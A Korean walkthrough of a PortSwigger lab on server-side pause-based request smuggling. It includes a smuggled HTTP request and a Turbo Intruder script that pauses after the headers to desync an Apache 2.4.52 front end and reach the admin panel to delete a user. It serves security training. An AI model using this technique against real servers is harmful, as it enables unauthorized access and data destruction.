# 서버 측 일시정지(pause) 기반 요청 스머글링

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/browser/pause-based-desync/lab-server-side-pause-based-request-smuggling)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

서버 측 pause 기반 요청 스머글링.

## 풀이

Apache 2.4.52의 pause 기반 CL.0: 서버 수준 리다이렉트를 일으키는 엔드포인트에서, 헤더 종료 후 본문 전송을 지연(pause)시키면 프런트엔드가 본문을 다음 요청으로 오해한다.

1. 서버 헤더가 Apache 2.4.52임을 확인한다. `GET /resources`(슬래시 없이)가 `/resources/`로 리다이렉트됨을 확인한다.
2. 그 요청을 Turbo Intruder로 보내 POST로 바꾸고 `Connection: keep-alive`, 본문에 완전한 `GET /admin/` 요청을 넣는다:

```
POST /resources HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR-SESSION-COOKIE
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: CORRECT

GET /admin/ HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

3. 헤더 끝(`\r\n\r\n`)에서 61초 일시정지하도록 Turbo Intruder 스크립트로 같은 요청을 두 번 큐잉한다:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1,
                           requestsPerConnection=500, pipeline=False)
    engine.queue(target.req, pauseMarker=['\r\n\r\n'], pauseTime=61000)
    engine.queue(target.req)
```

4. 리다이렉트가 발생하는 동안 지연으로 인해 백엔드가 본문의 `GET /admin/`을 별도 요청으로 처리 → 관리자 응답을 얻어 carlos를 삭제한다.

## 포인트

- Pause 기반 CL.0: 본문 전송을 늦추면 프런트엔드가 헤더까지만 전달하고 본문을 "다음 요청"으로 흘려 디싱크가 발생.
- 서버 수준 리다이렉트 엔드포인트가 트리거.
